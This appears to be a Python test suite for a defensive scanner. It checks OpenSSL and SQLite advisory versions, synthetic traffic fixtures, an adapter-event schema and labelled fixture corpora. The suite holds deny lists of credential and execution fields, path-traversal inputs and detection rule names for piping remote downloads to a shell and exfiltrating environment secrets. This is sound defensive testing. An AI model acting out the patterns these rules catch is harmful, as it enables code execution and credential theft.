        # 10 Nov (5), 17 Nov (3), 24 Nov (4), 1 Dec (1 AES-SIV).
        for cve in ("CVE-2026-88822", "CVE-2026-88823", "CVE-2026-95691",
                    "CVE-2026-95692", "CVE-2026-107496", "CVE-2026-35190",
                    "CVE-2026-107493", "CVE-2026-124709", "CVE-2026-84786",
                    "CVE-2026-107494", "CVE-2026-121482", "CVE-2026-84785",
                    "CVE-2026-120666"):
            self.assertIn(cve, result["advisory_id"])
        # The three Moderate issues in the 1 Dec advisory are 4.x-only and
        # do not affect 3.5; they must not be recorded as 3.5 exposure.
        for cve in ("CVE-2026-120665", "CVE-2026-120667", "CVE-2026-123780"):
            self.assertNotIn(cve, result["advisory_id"])
        self.assertNotIn("CVE-2026-35189", result["advisory_id"])
        malformed = bg.openssl_advisory_observation("OpenSSL 3.5.10-dev")
        self.assertEqual(malformed["status"], "unknown_unparseable_version")
        self.assertEqual(malformed["observed_version"], "unknown")

    def test_g12_openssl_evidence_date_and_freshness_window(self):
        self._check_advisory_window(bg.openssl_advisory_observation, (
            ("OpenSSL 3.5.9", "patch_status_review_required"),
            ("OpenSSL 3.5.10", "no_older_version_flag_for_this_rule"),
            ("OpenSSL 3.5.10-dev", "unknown_unparseable_version"),
            ("x" * 81, "unknown_unparseable_version"),
        ))

    def test_runtime_advisories_carry_snapshot_freshness(self):
        observation = bg.runtime_observation()
        for advisory in observation["advisories"]:
            self.assertIn(advisory["snapshot_freshness"], ("advisory_snapshot_current", "advisory_snapshot_stale", "advisory_snapshot_date_unknown"))

    def test_stale_advisory_snapshot_requires_review_exit(self):
        import io
        from contextlib import redirect_stdout
        with patch.object(bg.sys, "version_info", (3, 12, 16)), \
             patch.object(bg.expat, "version_info", (2, 11, 0)), \
             patch.object(bg.ssl, "OPENSSL_VERSION", "OpenSSL 3.5.10"), \
             patch.object(bg, "_snapshot_freshness", lambda *_args, **_kwargs: "advisory_snapshot_stale"):
            output = io.StringIO()
            with redirect_stdout(output):
                code = bg.main(["--workspace", str(self.workspace), "--project", "project", "--file", "safe.py"])
        self.assertEqual(code, 1)

    def test_openssl_35_older_versions_require_review(self):
        for version in ("3.5.0", "3.5.7", "3.5.8", "3.5.9"):
            with self.subTest(version=version):
                result = bg.openssl_advisory_observation("OpenSSL " + version)
                self.assertEqual(result["status"], "patch_status_review_required")
                self.assertEqual(result["observed_version"], version)

    def test_openssl_fixed_boundary_only_clears_version_flag(self):
        for version in ("3.5.10", "3.5.11"):
            result = bg.openssl_advisory_observation("OpenSSL " + version)
            self.assertEqual(result["status"], "no_older_version_flag_for_this_rule")
            self.assertEqual(result["vendor_backports"], "unknown")
            self.assertEqual(result["application_exposure"], "unknown")
            self.assertEqual(result["upstream_fixed_version"], "3.5.10")
            self.assertEqual(result["upstream_fixed_version_status"], "released 2026-12-01")
            self.assertNotIn("safe", json.dumps(result))

    def test_openssl_other_series_remain_unknown(self):
        for version in ("3.0.23", "3.4.8", "3.6.5", "4.0.3", "9.0.0"):
            result = bg.openssl_advisory_observation("OpenSSL " + version)
            self.assertEqual(result["status"], "unknown_series_not_covered")

    def test_openssl_unparseable_and_vendor_strings_not_echoed(self):
        for value in (None, 35, "", "LibreSSL 3.5.9", "OpenSSL 3.5.9-dev",
                      "OpenSSL 3.5.8-vendor-backport", "OpenSSL 3.5.9 /private/synthetic-marker",
                      "OpenSSL 3.5.9\n", "OpenSSL " + "9" * 5000):
            result = bg.openssl_advisory_observation(value)
            self.assertEqual(result["status"], "unknown_unparseable_version")
            self.assertEqual(result["observed_version"], "unknown")
            self.assertNotIn("synthetic-marker", json.dumps(result))

    def test_openssl_standard_date_is_not_echoed(self):
        result = bg.openssl_advisory_observation("OpenSSL 3.5.9 29 Sep 2026")
        self.assertEqual(result["observed_version"], "3.5.9")
        self.assertNotIn("29 Sep", json.dumps(result))

    def test_openssl_runtime_uses_linked_library_not_cli(self):
        with patch.object(bg.ssl, "OPENSSL_VERSION", "OpenSSL 3.5.8 29 Sep 2026"):
            report = bg.runtime_observation()
        result = next(item for item in report["advisories"] if item["component"] == "openssl")
        self.assertEqual(report["openssl"], "3.5.8")
        self.assertEqual(result["observation_source"], "python_ssl_linked_library")
        self.assertEqual(result["status"], "patch_status_review_required")

    def test_openssl_runtime_never_echoes_private_version_suffix(self):
        with patch.object(bg.ssl, "OPENSSL_VERSION", "OpenSSL 3.5.8 /private/synthetic-marker"):
            report = bg.runtime_observation()
        self.assertEqual(report["openssl"], "unknown")
        self.assertNotIn("synthetic-marker", json.dumps(report))

    def test_openssl_review_flag_affects_cli_exit_without_vulnerability_verdict(self):
        import io
        from contextlib import redirect_stdout
        with patch.object(bg.sys, "version_info", (3, 12, 16)), \
             patch.object(bg.expat, "version_info", (2, 11, 0)), \
             patch.object(bg.sqlite3, "sqlite_version_info", (3, 54, 0)):
            for version, expected in (("OpenSSL 3.5.9", 1), ("OpenSSL 3.5.10", 0), ("OpenSSL 3.5.11", 0)):
                output = io.StringIO()
                with patch.object(bg.ssl, "OPENSSL_VERSION", version), redirect_stdout(output):
                    code = bg.main(["--workspace", str(self.workspace), "--project", "project", "--file", "safe.py"])
                self.assertEqual(code, expected)
                report = json.loads(output.getvalue())
                self.assertEqual(report["security_verdict"], "not_provided")
                item = next(a for a in report["runtime"]["advisories"] if a["component"] == "openssl")
                self.assertEqual(item["pending_advisory"]["release_status"], "announced_release_unverified")

    def test_g6_sqlite_3540_boundary(self):
        for version, expected in (((3, 54, 0), "no_older_version_flag_for_this_rule"),
                                   ((3, 54, 1), "no_older_version_flag_for_this_rule"),
                                   ((3, 53, 4), "patch_status_review_required"),
                                   ((3, 45, 1), "patch_status_review_required")):
            with self.subTest(version=version):
                result = bg.sqlite_advisory_observation(version)
                self.assertEqual(result["status"], expected)
                self.assertEqual(result["observed_version"], ".".join(map(str, version)))
                self.assertEqual(result["upstream_fixed_version"], "3.54.0")
                self.assertEqual(result["covered_series"], "3")

    def test_g6_sqlite_advisory_set(self):
        result = bg.sqlite_advisory_observation((3, 54, 0))
        self.assertEqual(result["status"], "no_older_version_flag_for_this_rule")
        self.assertEqual(result["source"], "https://sqlite.org/cves.html")
        self.assertEqual(result["release_source"], "https://sqlite.org/changes.html")
        self.assertEqual(result["evidence_checked_on"], "2026-12-08")
        self.assertEqual(result["observation_source"], "python_sqlite3_linked_library")
        for cve in ("CVE-2026-119371", "CVE-2026-119372", "CVE-2026-119373", "CVE-2026-119374",
                    "CVE-2026-119375", "CVE-2026-119376", "CVE-2026-119377", "CVE-2026-119378",
                    "CVE-2026-119379", "CVE-2026-119591"):
            self.assertIn(cve, result["advisory_id"])
        # CVE-2026-119586 is a CLI-shell .recover issue, not a library issue:
        # it must not be cleared by the 3.54.0 library boundary.
        self.assertNotIn("CVE-2026-119586", result["advisory_id"])
        self.assertIn("CVE-2026-119586", result["cli_shell_note"])
        self.assertIn("through 3.54.1", result["cli_shell_note"])
        self.assertIn("3.55.0", result["cli_shell_note"])
        self.assertIn("not stated a fixed shell version", result["cli_shell_note"])
        self.assertEqual(result["vendor_backports"], "unknown")
        self.assertEqual(result["application_exposure"], "unknown")

    def test_g6_sqlite_other_series_remain_unknown(self):
        for version in ((2, 8, 17), (4, 0, 0)):
            with self.subTest(version=version):
                result = bg.sqlite_advisory_observation(version)
                self.assertEqual(result["status"], "unknown_series_not_covered")

    def test_g6_sqlite_unparseable_not_echoed(self):
        for value in (None, 354, "3.54.0", (3, 54), (3, 54, 0, 1), (3.0, 54, 0),
                      (3, 54, -1), (3, 54, 1000), (3, 54, "0"), "3.45.1 /private/synthetic-marker"):
            with self.subTest(value=value):
                result = bg.sqlite_advisory_observation(value)
                self.assertEqual(result["status"], "unknown_unparseable_version")
                self.assertEqual(result["observed_version"], "unknown")
                self.assertNotIn("synthetic-marker", json.dumps(result))

    def test_g6_sqlite_runtime_uses_linked_library(self):
        with patch.object(bg.sqlite3, "sqlite_version_info", (3, 53, 0)):
            report = bg.runtime_observation()
        result = next(item for item in report["advisories"] if item["component"] == "sqlite")
        self.assertEqual(report["sqlite"], "3.53.0")
        self.assertEqual(result["observation_source"], "python_sqlite3_linked_library")
        self.assertEqual(result["status"], "patch_status_review_required")

    def test_g6_sqlite_review_flag_affects_cli_exit_without_vulnerability_verdict(self):
        import io
        from contextlib import redirect_stdout
        with patch.object(bg.sys, "version_info", (3, 12, 16)), \
             patch.object(bg.expat, "version_info", (2, 11, 0)), \
             patch.object(bg.ssl, "OPENSSL_VERSION", "OpenSSL 3.5.10"):
            for version, expected in (((3, 45, 1), 1), ((3, 54, 0), 0)):
                output = io.StringIO()
                with patch.object(bg.sqlite3, "sqlite_version_info", version), redirect_stdout(output):
                    code = bg.main(["--workspace", str(self.workspace), "--project", "project", "--file", "safe.py"])
                self.assertEqual(code, expected)
                self.assertEqual(json.loads(output.getvalue())["security_verdict"], "not_provided")

    def test_no_subprocess_or_network_imports(self):
        source = Path(bg.__file__).read_text()
        import ast
        tree = ast.parse(source)
        imported = {node.names[0].name.split('.')[0] for node in ast.walk(tree) if isinstance(node, ast.Import)}
        self.assertTrue(imported.isdisjoint({"socket", "subprocess", "urllib", "requests", "http"}))


class Traffic(unittest.TestCase):
    def fixture(self):
        return {"schema": "bastionglass.traffic.v1", "source": "synthetic", "events": [{"direction": "out", "transport": "tls", "destination_policy": "approved", "bytes": 128}]}

    def run_fixture(self, value):
        return bg.analyze_synthetic_traffic(json.dumps(value).encode())

    def test_aggregate_only(self):
        report = self.run_fixture(self.fixture())
        self.assertEqual(report["totals"]["bytes_out"], 128)
        self.assertFalse(report["payloads_inspected"])
        self.assertFalse(report["live_traffic_observed"])

    def test_live_input_rejected(self):
        value = self.fixture()
        value["source"] = "live"
        with self.assertRaises(bg.BoundaryError):
            self.run_fixture(value)

    def test_payload_and_destination_fields_rejected(self):
        for key in ("payload", "url", "hostname", "ip", "cookie", "authorization", "token"):
            value = self.fixture()
            value["events"][0][key] = "synthetic private content"
            with self.assertRaises(bg.BoundaryError) as raised:
                self.run_fixture(value)
            self.assertEqual(str(raised.exception), "invalid_traffic_fixture")

    def test_unknown_and_plaintext_counts(self):
        value = self.fixture()
        value["events"] += [{"direction": "in", "transport": "plaintext", "destination_policy": "unapproved", "bytes": 10}, {"direction": "in", "transport": "unknown", "destination_policy": "unknown", "bytes": 1}]
        totals = self.run_fixture(value)["totals"]
        self.assertEqual(totals["plaintext_events"], 1)
        self.assertEqual(totals["unknown_transport_events"], 1)
        self.assertEqual(totals["unapproved_destination_events"], 1)

    def test_size_event_and_number_limits(self):
        for number in (True, -1, 2**30 + 1, 0.5, None):
            value = self.fixture()
            value["events"][0]["bytes"] = number
            with self.assertRaises(bg.BoundaryError):
                self.run_fixture(value)
        value = self.fixture()
        value["events"] *= 257
        with self.assertRaises(bg.BoundaryError):
            self.run_fixture(value)
        with self.assertRaises(bg.BoundaryError):
            bg.analyze_synthetic_traffic(b" " * (bg.MAX_TRAFFIC_BYTES + 1))

    def test_duplicate_nonfinite_nested_and_malformed_rejected(self):
        for raw in (b'{"source":"synthetic","source":"synthetic"}', b'{"x":NaN}', b'[' * 2000, b'\xff', b'null', b'[]'):
            with self.assertRaises(bg.BoundaryError):
                bg.analyze_synthetic_traffic(raw)

    def test_utf16_and_utf32_are_rejected_even_with_valid_json(self):
        text = json.dumps(self.fixture())
        for encoding in ("utf-16", "utf-16-le", "utf-16-be", "utf-32", "utf-32-le", "utf-32-be"):
            with self.subTest(encoding=encoding), self.assertRaises(bg.BoundaryError) as raised:
                bg.analyze_synthetic_traffic(text.encode(encoding))
            self.assertEqual(str(raised.exception), "invalid_traffic_fixture")

    def test_unknown_enums_rejected(self):
        for key in ("direction", "transport", "destination_policy"):
            value = self.fixture()
            value["events"][0][key] = "private.example"
            with self.assertRaises(bg.BoundaryError) as raised:
                self.run_fixture(value)
            self.assertNotIn("private.example", str(raised.exception))


class AdapterEvents(unittest.TestCase):
    """Phase-2 adapter-event harness (G19): synthetic documents only.

    Exercises the G7 schema in an isolated test environment — forbidden-field
    rejection, dropped-event counting, retention limits — with no live
    adapter connected and no telemetry. Documents are built in memory;
    nothing is read from or written to disk by the harness itself.
    """
    ADAPTER = "synthetic-adapter@1.0.0"
    SHA = "a" * 64

    def event(self, **overrides):
        value = {
            "observed_at": "2026-11-30T02:00:00Z",
            "adapter": self.ADAPTER,
            "event_type": "file_observed",
            "path": "src/app.py",
            "content_sha256": self.SHA,
            "finding_id": "F-1",
            "severity": "info",
            "count": 1,
        }
        value.update(overrides)
        return value

    def document(self, events):
        return {"schema": "bastionglass.adapter-event.v1", "adapter": self.ADAPTER, "events": events}

    def run_document(self, value):
        return bg.analyze_adapter_events(json.dumps(value).encode())

    def test_valid_document_aggregates_metadata_only(self):
        events = [
            self.event(event_type="file_observed", severity="info", finding_id="F-1", count=2),
            self.event(event_type="finding_reported", severity="review_required", path="src/other.py", finding_id="F-2", count=3),
            self.event(event_type="runtime_observed", severity="unknown", path="notes.md", content_sha256=None, finding_id=None, count=0),
        ]
        result = self.run_document(self.document(events))
        self.assertEqual(result["schema"], "bastionglass.adapter-summary.v1")
        self.assertEqual(result["adapter"], self.ADAPTER)
        self.assertEqual(result["adapter_status"], "active")
        self.assertEqual(result["events_accepted"], 3)
        self.assertEqual(result["events_rejected_forbidden_field"], 0)
        self.assertEqual(result["events_dropped_over_cap"], 0)
        self.assertEqual(result["events_not_processed_after_disable"], 0)
        self.assertEqual(result["events_by_type"], {"adapter_status": 0, "file_observed": 1, "finding_reported": 1, "runtime_observed": 1})
        self.assertEqual(result["events_by_severity"], {"info": 1, "review_required": 1, "unknown": 1})
        self.assertEqual(result["finding_ids"], ["F-1", "F-2"])
        self.assertEqual(result["total_count"], 5)
        self.assertFalse(result["live_telemetry_connected"])
        self.assertFalse(result["retained_after_report"])
        self.assertEqual(result["security_verdict"], "not_provided")
        # Retention limit: no event content — no path, timestamp or hash —
        # is retained or emitted in the summary.
        data = json.dumps(result)
        self.assertNotIn("src/app.py", data)
        self.assertNotIn("src/other.py", data)
        self.assertNotIn("2026-11-30T02:00:00Z", data)
        self.assertNotIn(self.SHA, data)

    def test_empty_document_is_a_valid_empty_summary(self):
        result = self.run_document(self.document([]))
        self.assertEqual(result["events_accepted"], 0)
        self.assertEqual(result["total_count"], 0)
        self.assertEqual(result["finding_ids"], [])
        self.assertEqual(result["adapter_status"], "active")

    def test_forbidden_field_rejects_whole_event_and_counts(self):
        bad = self.event()
        bad["token"] = "synthetic-private-value"
        events = [self.event(), bad, self.event(path="src/third.py", finding_id="F-3")]
        result = self.run_document(self.document(events))
        self.assertEqual(result["events_accepted"], 2)
        self.assertEqual(result["events_rejected_forbidden_field"], 1)
        self.assertEqual(result["adapter_status"], "incomplete")
        self.assertIsNone(result["finding_ids"])
        self.assertNotIn("synthetic-private-value", json.dumps(result))

    def test_forbidden_field_with_null_value_still_rejected(self):
        # ADAPTERS.md §7.2: a forbidden field containing null is still
        # forbidden — the field itself must not exist.
        bad = self.event()
        bad["token"] = None
        result = self.run_document(self.document([self.event(), bad]))
        self.assertEqual(result["events_accepted"], 1)
        self.assertEqual(result["events_rejected_forbidden_field"], 1)

    def test_executable_fields_are_forbidden(self):
        for key in ("command", "exec", "script", "args", "env", "cwd", "shell", "url", "endpoint"):
            with self.subTest(field=key):
                bad = self.event()
                bad[key] = "MARKER-EXEC-VALUE-7Q"
                result = self.run_document(self.document([bad]))
                self.assertEqual(result["events_accepted"], 0)
                self.assertEqual(result["events_rejected_forbidden_field"], 1)
                self.assertNotIn("MARKER-EXEC-VALUE-7Q", json.dumps(result))

    def test_forbidden_field_name_match_is_case_insensitive(self):
        bad = self.event()
        bad["TOKEN"] = "synthetic-private-value"
        result = self.run_document(self.document([bad]))
        self.assertEqual(result["events_rejected_forbidden_field"], 1)
        self.assertNotIn("synthetic-private-value", json.dumps(result))

    def test_forbidden_threshold_disables_adapter_for_the_run(self):
        forbidden = []
        for index in range(4):
            event = self.event()
            event["secret"] = f"MARKER-SECRET-{index}"
            forbidden.append(event)
        events = [self.event(), self.event(path="src/second.py", finding_id="F-2")] + forbidden + [self.event(path="src/late.py", finding_id="F-9")]
        result = self.run_document(self.document(events))
        self.assertEqual(result["events_accepted"], 2)
        self.assertEqual(result["events_rejected_forbidden_field"], 4)
        self.assertEqual(result["adapter_status"], "disabled_forbidden_fields")
        # The event after the threshold was never processed, never trusted.
        self.assertEqual(result["events_not_processed_after_disable"], 1)
        self.assertNotIn("F-9", json.dumps(result))
        self.assertNotIn("MARKER-SECRET", json.dumps(result))

    def test_events_over_cap_are_dropped_and_counted_never_read(self):
        # Minimal events keep the 260-event document under the 64 KiB cap,
        # so the cap under test is the event count, not the document size.
        events = [self.event(path="a.py", content_sha256=None, finding_id=None, count=0) for _ in range(260)]
        # A forbidden field past the cap must not be counted: dropped events
        # are never read, only counted as dropped.
        events[259]["token"] = "MARKER-PRIVATE-VALUE-7Q"
        result = self.run_document(self.document(events))
        self.assertEqual(result["events_accepted"], 256)
        self.assertEqual(result["events_dropped_over_cap"], 4)
        self.assertEqual(result["events_rejected_forbidden_field"], 0)
        self.assertIsNone(result["total_count"])
        self.assertNotIn("MARKER-PRIVATE-VALUE-7Q", json.dumps(result))

    def test_extra_unknown_field_rejects_document(self):
        bad = self.event()
        bad["mystery"] = "synthetic"
        with self.assertRaises(bg.BoundaryError) as raised:
            self.run_document(self.document([bad]))
        self.assertEqual(str(raised.exception), "invalid_adapter_document")
        value = self.document([self.event()])
        value["extra"] = "synthetic"
        with self.assertRaises(bg.BoundaryError) as raised:
            self.run_document(value)
        self.assertEqual(str(raised.exception), "invalid_adapter_document")

    def test_malformed_documents_rejected(self):
        for raw in (
            b'{"schema":"bastionglass.adapter-event.v1","schema":"bastionglass.adapter-event.v1"}',
            b'{"schema":"bastionglass.adapter-event.v1","adapter":"a@1","events":[],"x":NaN}',
            b'[' * 2000,
            b'\xff',
            b'null',
            b'[]',
        ):
            with self.subTest(raw=raw[:40]), self.assertRaises(bg.BoundaryError) as raised:
                bg.analyze_adapter_events(raw)
            self.assertEqual(str(raised.exception), "invalid_adapter_document")
        for value in (
            self.document([self.event()]) | {"schema": "bastionglass.adapter-event.v2"},
            self.document([self.event()]) | {"adapter": "no-version-here"},
            self.document("not-a-list"),
        ):
            with self.subTest(value=str(value)[:60]), self.assertRaises(bg.BoundaryError) as raised:
                self.run_document(value)
            self.assertEqual(str(raised.exception), "invalid_adapter_document")
        with self.assertRaises(bg.BoundaryError):
            bg.analyze_adapter_events(b" " * (bg.MAX_ADAPTER_DOCUMENT_BYTES + 1))
        text = json.dumps(self.document([self.event()]))
        with self.assertRaises(bg.BoundaryError):
            bg.analyze_adapter_events(text.encode("utf-16"))

    def test_event_field_validation(self):
        cases = [
            ("bad event_type", self.event(event_type="exfiltrated")),
            ("bad severity", self.event(severity="critical")),
            ("array event type", self.event(event_type=[])),
            ("object severity", self.event(severity={})),
            ("non-ASCII fraction", self.event(observed_at="2026-11-30T02:00:00.١Z")),
            ("non-UTC offset", self.event(observed_at="2026-11-30T02:00:00+01:00")),
            ("too many path components", self.event(path="a/" * 12 + "f.py")),
            ("path too long", self.event(path=("a" * 100 + "/") * 6 + "f.py")),
            ("impossible timestamp", self.event(observed_at="2026-13-30T02:00:00Z")),
            ("naive timestamp", self.event(observed_at="2026-11-30 02:00:00")),
            ("uppercase hash", self.event(content_sha256="A" * 64)),
            ("short hash", self.event(content_sha256="a" * 63)),
            ("non-string hash", self.event(content_sha256=123)),
            ("finding id too long", self.event(finding_id="F" * 129)),
            ("boolean count", self.event(count=True)),
            ("negative count", self.event(count=-1)),
            ("count over cap", self.event(count=1_000_001)),
            ("fractional count", self.event(count=1.5)),
            ("traversal path", self.event(path="../secret.py")),
            ("absolute path", self.event(path="/etc/passwd")),
            ("event adapter mismatch", self.event(adapter="other-adapter@2.0.0")),
            ("missing key", {k: v for k, v in self.event().items() if k != "count"}),
            ("non-object event", "not-an-event"),
        ]
        for label, event in cases:
            with self.subTest(case=label), self.assertRaises(bg.BoundaryError) as raised:
                self.run_document(self.document([event]))
            self.assertEqual(str(raised.exception), "invalid_adapter_document")

    def test_retention_limits_no_state_no_writes_no_echo(self):
        with tempfile.TemporaryDirectory(prefix="bastionglass-adapter-test-") as tmp:
            before = set(os.listdir(tmp))
            first = self.run_document(self.document([self.event(finding_id="FIRST-FINDING")]))
            second = self.run_document(self.document([self.event(finding_id="SECOND-FINDING")]))
            self.assertEqual(set(os.listdir(tmp)), before)
            # No cross-run state: the second summary carries nothing from
            # the first document, and neither summary echoes event content.
            self.assertNotIn("FIRST-FINDING", json.dumps(second))
            self.assertEqual(first["finding_ids"], ["FIRST-FINDING"])
            self.assertEqual(second["finding_ids"], ["SECOND-FINDING"])
            # The summary carries aggregates only: no event list, no raw
            # document, no per-event record survives the call.
            self.assertNotIn('"events":', json.dumps(first))
            self.assertNotIn('"raw":', json.dumps(first))

    def workspace_events(self, source, names, finding_ids):
        with tempfile.TemporaryDirectory(prefix="bastionglass-g67-") as tmp:
            project = Path(tmp) / "project"
            project.mkdir()
            for name in names:
                shutil.copyfile(source / name, project / name)
            report = bg.scan(tmp, "project", names)
        self.assertTrue(report["complete"])
        events = [
            self.event(path=name, content_sha256=item["sha256"], finding_id=finding,
                       event_type="finding_reported" if finding else "file_observed",
                       severity="review_required" if finding else "info")
            for name, item, finding in zip(names, report["files"], finding_ids, strict=True)
        ]
        return report, events

    def test_g67_benign_workspace_claims_do_not_join_scan(self):
        source = Path(bg.__file__).parent / "fixtures" / "benign"
        names = sorted(p.name for p in source.iterdir() if p.suffix in (".sh", ".py"))
        rule = "code.split_download_and_execute_candidate"
        report, events = self.workspace_events(source, names, [rule] * len(names))
        self.assertEqual(len(names), 64)
        clean = [event for item, event in zip(report["files"], events, strict=True)
                 if not item["findings"]]
        self.assertEqual(len(clean), 63)
        before = json.dumps(report, sort_keys=True)
        result = self.run_document(self.document(clean))
        self.assertEqual(result["events_by_type"]["finding_reported"], 63)
        self.assertEqual(result["events_by_severity"]["review_required"], 63)
        self.assertEqual(result["finding_ids"], [rule])
        self.assertEqual(self.run_document(self.document(events))["events_accepted"], 64)
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual(json.dumps(report, sort_keys=True), before)
        self.assertEqual(report["cross_file_correlations"]["correlations"], [])
        self.assertEqual(report["cross_file_archive_correlations"]["correlations"], [])
        self.assertNotIn("adapter_observations", report)

    def test_g67_v20_label_replay(self):
        corpus = Path(bg.__file__).parent / "corpus" / "v20"
        labels = json.loads((corpus / "manifest.json").read_text())["entries"]
        entries = [entry for entry in labels if entry["expected_outcome"] == "rules"
                   and entry["category"] in ("positive", "negative")]
        self.assertEqual(len(entries), 196)
        self.assertEqual(sum(bool(entry["expected_rules"]) for entry in entries), 102)
        claim = "study.source_candidate"
        totals = {"info": 0, "review_required": 0, "unknown": 0}
        for positive in (True, False):
            names = [entry["file"] for entry in entries
                     if bool(entry["expected_rules"]) == positive]
            for start in range(0, len(names), 64):
                batch = names[start:start + 64]
                _, events = self.workspace_events(
                    corpus / "fixtures", batch, [claim if positive else None] * len(batch))
                result = self.run_document(self.document(events))
                self.assertEqual(result["events_accepted"], len(batch))
                self.assertEqual(result["events_by_severity"]["review_required"],
                                 len(batch) if positive else 0)
                self.assertEqual(result["events_by_severity"]["info"],
                                 0 if positive else len(batch))
                self.assertEqual(result["finding_ids"], [claim] if positive else [])
                for severity in totals:
                    totals[severity] += result["events_by_severity"][severity]
        self.assertEqual(totals, {"info": 94, "review_required": 102, "unknown": 0})

    def test_g67_document_and_event_caps(self):
        events = [self.event(path="a.py", content_sha256=None, finding_id=None)] * 256
        raw = json.dumps(self.document(events), separators=(",", ":")).encode()
        self.assertLess(len(raw), 65536)
        at_limit = bg.analyze_adapter_events(raw.ljust(65536, b" "))
        self.assertEqual(at_limit["events_accepted"], 256)
        self.assertEqual(at_limit["events_dropped_over_cap"], 0)
        beyond = self.run_document(self.document(events + [self.event(token=None), 0]))
        self.assertEqual(beyond["events_accepted"], 256)
        self.assertEqual(beyond["events_dropped_over_cap"], 2)
        self.assertEqual(beyond["events_rejected_forbidden_field"], 0)
        for bad in (raw[:-1], raw.ljust(65537, b" ")):
            with self.assertRaisesRegex(bg.BoundaryError, "^invalid_adapter_document$"):
                bg.analyze_adapter_events(bad)
        self.assertEqual(bg.analyze_adapter_events(raw)["events_accepted"], 256)

    def test_g67_mixed_threshold_accounting(self):
        forbidden = self.event(token="private-marker", finding_id="rejected")
        before = self.event(finding_id="before")
        after = self.event(finding_id="after")
        for violations, status, accepted, skipped in (
            (3, "incomplete", 2, 0),
            (4, "disabled_forbidden_fields", 1, 2),
        ):
            with self.subTest(violations=violations):
                events = [before] + [forbidden] * violations + [after, forbidden]
                if violations == 3:
                    events.pop()
                result = self.run_document(self.document(events))
                self.assertEqual(result["adapter_status"], status)
                self.assertEqual(result["events_accepted"], accepted)
                self.assertEqual(result["events_rejected_forbidden_field"], violations)
                self.assertEqual(result["events_not_processed_after_disable"], skipped)
                self.assertIsNone(result["finding_ids"])
                for marker in ("private-marker", '"token"', '"rejected"'):
                    self.assertNotIn(marker, json.dumps(result))

    def test_g67_decoded_objects_released_after_summary(self):
        class TrackedObject(dict):
            pass

        decoded = []

        def track(pairs):
            value = TrackedObject(original_hook(pairs))
            decoded.append(weakref.ref(value))
            return value

        original_hook = bg._no_duplicates
        with (
            patch.object(bg, "_no_duplicates", new=track),
            patch("os.open", side_effect=AssertionError("unexpected file access")),
            patch("builtins.open", side_effect=AssertionError("unexpected file access")),
        ):
            result = self.run_document(self.document([self.event()]))
        self.assertEqual(len(decoded), 2)
        self.assertTrue(all(ref() is None for ref in decoded))
        self.assertEqual(result["finding_ids"], ["F-1"])
        self.assertFalse(result["retained_after_report"])


class Corpus(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(prefix="bastionglass-corpus-test-")
        self.corpus = Path(self.tmp.name) / "corpus"
        (self.corpus / "fixtures").mkdir(parents=True)

    def tearDown(self):
        self.tmp.cleanup()

    def entry(self, entry_id, name, category, rules, outcome, note="synthetic"):
        return {"id": entry_id, "file": name, "category": category, "expected_rules": rules, "expected_outcome": outcome, "note": note}

    def multifile_entry(self, entry_id, names, category, outcome, note="synthetic", correlation=None):
        entry = {"id": entry_id, "files": names, "category": category, "expected_rules": [], "expected_outcome": outcome, "note": note}
        if correlation is not None:
            entry["correlation"] = correlation
        return entry

    def write_corpus(self, entries, files, raw_manifest=None, schema="bastionglass.corpus.v1", version="1"):
        for name, content in files.items():
            path = self.corpus / "fixtures" / name
            if isinstance(content, bytes):
                path.write_bytes(content)
            else:
                path.write_text(content)
        if raw_manifest is not None:
            (self.corpus / "manifest.json").write_bytes(raw_manifest)
        else:
            (self.corpus / "manifest.json").write_text(json.dumps({"schema": schema, "version": version, "entries": entries}))
        return str(self.corpus)

    def shipped_corpus(self):
        return str(Path(bg.__file__).parent / "corpus" / "v1")

    def shipped_corpus_v2(self):
        return str(Path(bg.__file__).parent / "corpus" / "v2")

    def shipped_corpus_v3(self):
        return str(Path(bg.__file__).parent / "corpus" / "v3")

    def shipped_corpus_v4(self):
        return str(Path(bg.__file__).parent / "corpus" / "v4")

    def shipped_corpus_v5(self):
        return str(Path(bg.__file__).parent / "corpus" / "v5")

    def shipped_corpus_v6(self):
        return str(Path(bg.__file__).parent / "corpus" / "v6")

    def shipped_corpus_v7(self):
        return str(Path(bg.__file__).parent / "corpus" / "v7")

    def shipped_corpus_v8(self):
        return str(Path(bg.__file__).parent / "corpus" / "v8")

    def shipped_corpus_v9(self):
        return str(Path(bg.__file__).parent / "corpus" / "v9")

    def shipped_corpus_v10(self):
        return str(Path(bg.__file__).parent / "corpus" / "v10")

    def shipped_corpus_v11(self):
        return str(Path(bg.__file__).parent / "corpus" / "v11")

    def shipped_corpus_v12(self):
        return str(Path(bg.__file__).parent / "corpus" / "v12")

    def test_shipped_corpus_v1_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "1")
        self.assertEqual(result["entries_evaluated"], 20)
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["overall"]["precision"], 1.0)
        self.assertEqual(result["overall"]["recall"], 1.0)
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                if rule_id in ("code.remote_pipe_to_shell_candidate",
                               "code.env_exfiltration_candidate",
                               "code.encoded_payload_to_shell_candidate",
                               "code.credential_in_network_data_candidate",
                               "code.credential_in_header_or_url_candidate",
                               "code.split_download_and_execute_candidate",
                               "code.credential_in_other_header_candidate",
                               "code.split_download_and_execute_remote_name_candidate",
                               "code.archive_extract_and_execute_candidate"):
                    # Corpus v1 predates the G9 rule, the G13 rule, the
                    # G16 rule, the G21 rule, the G23 rule, the G25 rule,
                    # the G27 rule and the G29 rule: no fixture exercises
                    # any of them, so their per-rule rates are undefined
                    # here; each is defined in its own corpus version —
                    # v2 (G10), v3 (G14), v4 (G17), v5 (G22), v6 (G24)
                    # for the G23 rule, v7 (G26) for the G25 rule,
                    # v8 (G28) for the G27 rule, v9 (G30) for the
                    # G29 rule and v13 (G42) for the G41 rule.
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        # Fixture content (including the synthetic credential value) is never echoed.
